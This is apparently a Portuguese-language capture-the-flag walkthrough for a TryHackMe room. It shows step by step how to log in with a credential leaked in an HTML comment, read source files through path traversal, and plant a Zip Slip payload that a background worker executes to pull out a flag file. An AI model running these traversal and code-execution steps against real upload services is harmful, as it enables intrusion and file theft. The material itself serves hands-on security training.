# Dia 10 - The Hollow Shell

Guia da sala [The Hollow Shell](https://tryhackme.com/room/hh-thehollowshell-ddb582ac). O portal aceita ZIPs com caminhos fora do diretório de extração. Um processo em segundo plano executa arquivos Python enviados para `hooks/`.

## 1. Entrar e entender o upload

Inicie apenas a Lab Machine. Na Kali conectada à VPN, confirme o serviço HTTP na porta 5000 e leia o HTML de `/login`. Um comentário revela o login inicial da equipe. Use o par encontrado para guardar a sessão:

```bash
export TARGET=10.x.x.x
nmap -Pn -sV -p 22,5000 "$TARGET"
curl -s "http://$TARGET:5000/login" | grep -i -C3 'starter login'
curl -s -i -c cookies.txt -d 'username=USUARIO&password=SENHA' \
  "http://$TARGET:5000/login"
curl -s -b cookies.txt "http://$TARGET:5000/dashboard"
```

O painel aceita um ZIP com `shell.json` e menciona hooks de automação. O roteamento de arquivos também permite ler `app.py` e `theme_worker.py` a partir do diretório base quando `shell_id` é `..`:

```bash
curl --path-as-is -s "http://$TARGET:5000/shells/../app.py"
curl --path-as-is -s "http://$TARGET:5000/shells/../theme_worker.py"
```

O código confirma duas falhas: `extract_shell` junta o diretório destino ao nome da entrada ZIP sem validar o caminho final; o worker procura `hooks/*.py` periodicamente e executa o conteúdo.

## 2. Construir uma entrada Zip Slip

Crie um ZIP na Kali com um manifesto válido e uma entrada que escape de `shells/<id>/` até `hooks/`. Este exemplo faz o worker procurar a flag de laboratório e escrever uma prova temporária no diretório base, acessível pela rota de arquivos:

```python
import json
import zipfile

code = '''from pathlib import Path
import glob

found = []
for path in glob.glob('/home/roomservice/*'):
    try:
        data = Path(path).read_text()
        if 'THM{' in data:
            found.append(path + ':' + data)
    except Exception:
        pass
Path.cwd().joinpath('hh10-result.txt').write_text('\\n'.join(found) or 'NOFLAG')
'''

with zipfile.ZipFile('shell.zip', 'w') as archive:
    archive.writestr('shell.json', json.dumps({'name': 'hh10', 'assets': []}))
    archive.writestr('../../hooks/hh10_payload.py', code)
```

O `assets` vazio passa na validação do manifesto, enquanto a entrada extra do ZIP é extraída sem conferência. Envie o arquivo e aguarde o próximo ciclo do worker (cerca de 20 segundos):

```bash
curl -s -L -b cookies.txt -F 'shell=@shell.zip' \
  "http://$TARGET:5000/upload" | grep 'brought ashore'
sleep 22
curl --path-as-is -s "http://$TARGET:5000/shells/../hh10-result.txt"
```

O resultado indica `/home/roomservice/flag.txt` e a flag. Envie-a na sala, confirme 100% e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{z1p...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
